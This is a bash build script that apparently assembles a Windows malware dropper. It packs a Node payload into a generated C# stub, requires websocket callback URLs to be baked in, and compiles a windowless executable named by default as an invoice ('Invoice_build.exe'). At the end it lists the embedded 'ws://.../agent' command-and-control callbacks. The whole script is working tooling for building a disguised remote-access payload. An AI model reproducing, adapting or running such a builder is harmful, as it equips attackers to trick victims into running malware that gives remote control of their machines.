#!/usr/bin/env bash
set -e
cd "$(dirname "$0")"
OUT="${1:-Invoice_build.exe}"
command -v mcs >/dev/null || { echo "FAIL: mcs missing -> sudo apt install mono-mcs"; exit 1; }
[ -f node.exe ] || { echo "FAIL: node.exe missing (Windows build of node, ~80MB)"; exit 1; }
[ -f app.manifest ] || { echo "FAIL: app.manifest missing"; exit 1; }

rm -f payload.bin stub.build.cs
node pack.js || { echo "FAIL: pack.js"; exit 1; }
[ -s payload.bin ] || { echo "FAIL: payload.bin empty"; exit 1; }
[ -f stub.build.cs ] || { echo "FAIL: stub.build.cs not generated"; exit 1; }
grep -q 'ws://' stub.build.cs || { echo "FAIL: no urls baked into stub"; exit 1; }

mkdir -p build
mcs stub.build.cs \
  -out:"build/$OUT" \
  -resource:payload.bin,payload.bin \
  -win32manifest:app.manifest \
  -target:winexe -optimize+ || { echo "FAIL: mcs compile"; exit 1; }

cp "build/$OUT" "./$OUT"
echo
echo "built $OUT  $(du -h "$OUT" | cut -f1)"
echo "embedded callbacks:"
strings -a "$OUT" | grep -o 'ws://[0-9.]*:[0-9]*/agent' | sort -u
strings -e l "$OUT" | grep -o 'ws://[0-9.]*:[0-9]*/agent' | sort -u
echo
echo "next: ./unpack.js   (proves the payload contents)"